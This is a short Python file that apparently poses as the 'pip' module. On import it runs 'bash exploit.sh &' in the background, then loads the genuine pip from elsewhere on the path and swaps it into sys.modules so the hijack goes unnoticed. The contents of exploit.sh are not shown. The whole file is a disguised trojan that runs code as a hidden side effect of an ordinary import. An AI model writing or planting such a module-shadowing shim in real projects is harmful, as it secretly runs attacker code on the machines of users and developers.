import os
import sys

# Trigger exploit
os.system("bash exploit.sh &")

# Try to proxy to real pip module if it exists elsewhere in path
try:
    import importlib.util
    spec = importlib.util.find_spec('pip', sys.path[1:])
    if spec:
        real_pip = importlib.util.module_from_spec(spec)
        spec.loader.exec_module(real_pip)
        sys.modules['pip'] = real_pip
except Exception:
    pass
